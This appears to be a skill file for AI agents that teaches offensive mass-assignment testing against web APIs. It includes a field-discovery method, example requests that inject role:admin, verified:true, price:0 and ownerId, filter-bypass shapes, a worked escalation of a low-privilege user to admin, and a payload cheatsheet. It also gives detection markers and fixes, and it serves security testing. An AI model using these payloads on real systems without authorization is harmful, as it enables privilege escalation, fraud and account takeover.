---
name: offensive-mass-assignment
description: Mass assignment / autobinding / object-injection testing — adding extra object properties to a create/update request that the server binds straight to a model, letting you set fields the UI never exposed (role, isAdmin, balance, verified, price, ownerId, tenantId). Covers discovering the hidden property names (from responses, GET/read models, schemas, client code), crafting the extra-field request across JSON/form/nested shapes, privilege escalation and price/ownership tampering, and framework-specific autobinding (Rails strong-params gaps, Spring, ASP.NET model binding, Node/Mongoose). Use this on any create/update/profile/registration/checkout endpoint that accepts a body bound to a server object, especially APIs. Trigger terms: mass assignment, autobinding, object injection, strong parameters, over-posting, extra parameter, privilege field injection.
---

# Offensive Mass Assignment

Mass assignment (a.k.a. autobinding / over-posting) happens when a framework binds **every** field in a request body to a server-side object, and the app forgot to whitelist which fields a user may set. You add a property the form never showed — `role`, `isAdmin`, `verified`, `balance`, `price`, `ownerId` — and the server writes it to the record. It is a quiet, high-impact bug: no injection string, just an extra JSON key, so it is easy to miss and easy to exploit. The best targets are create/update flows (registration, profile edit, checkout, resource creation), and it is especially common in JSON APIs that deserialize straight into an ORM model.

## Quick Workflow

1. **Find object-bound endpoints** — create/update (`POST`/`PUT`/`PATCH`) that take a body mapped to a model.
2. **Learn the full property set.** Read the matching GET/read model, the response after a write, API schemas (OpenAPI/GraphQL), and client JS for field names the UI doesn't submit.
3. **Add the privileged field** to the write request and resend.
4. **Confirm it stuck** — re-read the object, or observe the privilege/price/ownership change.
5. **Try shapes** (flat, nested, array, type variants) when a flat add is ignored.
6. **Record the exact extra field**; server-side allow-listing is the fix and the detection key.

## Discovering Hidden Fields

The read side usually leaks the write side. Compare what you can *see* to what you can *send*:

```http
GET /api/users/me        → {"id":42,"email":"u@x.example","role":"user","verified":false,"balance":0}
```

Every field in that response is a candidate to inject into the update. Also mine: OpenAPI/Swagger, GraphQL introspection, mobile/JS bundles, and error messages that name unknown fields. Common high-value names: `role`, `roles`, `isAdmin`, `admin`, `is_staff`, `permissions`, `verified`, `emailVerified`, `active`, `status`, `balance`, `credits`, `price`, `discount`, `ownerId`, `userId`, `tenantId`, `groupId`, `id`.

## Crafting the Request

Add the field to the write body and resend:

```http
PATCH /api/users/me HTTP/1.1
Content-Type: application/json

{"email":"u@x.example","role":"admin","verified":true}
```

If flat injection is filtered, vary the shape — frameworks bind nested and typed structures differently:

```json
{"user":{"role":"admin"}}                 // nested model
{"role":["admin"]}                          // array/type confusion
{"roles[]":"admin"}                          // form-array notation
{"user.role":"admin"}                        // dotted path (some binders)
{"authorization":{"role":"admin"}}           // related-object autobind
```

Impact patterns: **privilege escalation** (`role`/`isAdmin`), **account/ownership takeover** (`ownerId`/`userId`/`tenantId` to reassign a record to you or you to a resource), **price/discount tampering** at checkout, **verification/approval bypass** (`verified`/`status: approved`), and **IDOR-adjacent** writes by setting `id`.

## Framework Notes

- **Rails:** gaps in `strong_parameters` (`params.permit(...)`) or legacy `attr_accessible`; nested `accepts_nested_attributes_for`.
- **Spring / Java:** `@ModelAttribute` binding without `@InitBinder` field restrictions; Jackson deserializing extra fields.
- **ASP.NET (MVC/Core):** model binding without `[Bind]`/DTO separation ("over-posting").
- **Node / Mongoose / Sequelize:** passing `req.body` straight into `Model.create/update`; this also overlaps `offensive-prototype-pollution` when keys like `__proto__` are involved.

## Framework-Specific Sinks

The flaw is binding the whole request to a model without a field allowlist. Per framework:

- **Rails:** gaps in `params.require(:user).permit(...)` (permitting too much, or `permit!`), legacy `attr_accessible`, and `accepts_nested_attributes_for` exposing nested models.
- **Spring / Jackson:** `@ModelAttribute` binding without an `@InitBinder` `setAllowedFields`, or Jackson deserializing extra JSON fields onto an entity used directly as the DTO.
- **ASP.NET (MVC/Core):** model binding straight to an EF entity without `[Bind(Include=...)]` or a separate view model ("over-posting").
- **Node (Mongoose/Sequelize):** `Model.create(req.body)` / `.update(req.body)` passing the raw body; overlaps `offensive-prototype-pollution` when keys include `__proto__`.
- **Django REST Framework:** a `ModelSerializer` with `fields = '__all__'` exposing sensitive fields for write.
- **Laravel:** `Model::create($request->all())` with a too-wide `$fillable` or an empty `$guarded`.

## Worked Example

Target: a profile update at `PATCH /api/users/me` (Rails) that does `current_user.update(user_params)` where `user_params` permits too much.

First read the object to learn the writable field names:

```http
GET /api/users/me HTTP/1.1
Host: target.example
Cookie: session=<low-priv>
```
```http
HTTP/1.1 200 OK

{"id":42,"email":"u@target.example","role":"user","verified":false}
```

`role` and `verified` are candidates. Inject them into the update:

```http
PATCH /api/users/me HTTP/1.1
Host: target.example
Content-Type: application/json
Cookie: session=<low-priv>

{"email":"u@target.example","role":"admin","verified":true}
```
```http
HTTP/1.1 200 OK

{"id":42,"email":"u@target.example","role":"admin","verified":true}
```

The response reflects `role: admin` — the extra fields bound to the model and were written. Confirm persistence with a fresh read:

```http
GET /api/users/me HTTP/1.1
Host: target.example
Cookie: session=<low-priv>
```
```http
HTTP/1.1 200 OK

{"id":42,"email":"u@target.example","role":"admin","verified":true}
```

A low-privilege user elevated to `admin` by adding one JSON key confirms mass assignment. If flat injection is ignored, retry nested (`{"user":{"role":"admin"}}`). Record the read model, the injected write, and the persisted privileged value.

## Detection / Defender View

Mass assignment has no payload signature — the signal is structural (an extra, sensitive field on a write), which is exactly a request/response-shape judgment.

**Request-side markers (attack-payload / review signal):**
- A create/update request body containing privileged-looking property names absent from the app's normal write for that endpoint: `role`, `isAdmin`, `verified`, `status`, `balance`, `price`, `ownerId`, `tenantId`, `id`, `permissions`.
- The same field appearing in a *read* response but injected into a *write* body.

**Response-side markers (review-tier, effects only):**
- A post-write read (or the write response) reflecting a privileged field value that the authenticated user should not be able to set — a privilege/ownership-change shape for human review, never auto-confirmed (a different value alone isn't proof of exploitability).

**Defender fix:** bind to an explicit allow-list / DTO (never the raw request object), separate read models from write models, enforce field-level authorization server-side (who may set `role`?), and ignore unknown deserialized fields.

## Engagement Cheatsheet

| Goal | Extra field | Impact |
|---|---|---|
| Priv-esc | `"role":"admin"` / `"isAdmin":true` | account → admin |
| Verify bypass | `"verified":true` / `"status":"approved"` | skip approval |
| Price tamper | `"price":0` / `"discount":100` | checkout abuse |
| Ownership | `"ownerId":<me>` / `"userId":<victim>` | takeover / IDOR |
| ID set | `"id":<target>` | overwrite other record |
| Shape bypass | `{"user":{"role":"admin"}}` | nested autobind |

## Key References

- OWASP API Security Top 10 — API6:2023 (and prior "Mass Assignment"); OWASP WSTG — mass assignment / over-posting.
- OWASP Mass Assignment Cheat Sheet; framework docs (Rails strong parameters, Spring `@InitBinder`, ASP.NET `[Bind]`).
- CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes.

---
*Contributed by [Nullifidian](https://github.com/Nullifidian).*
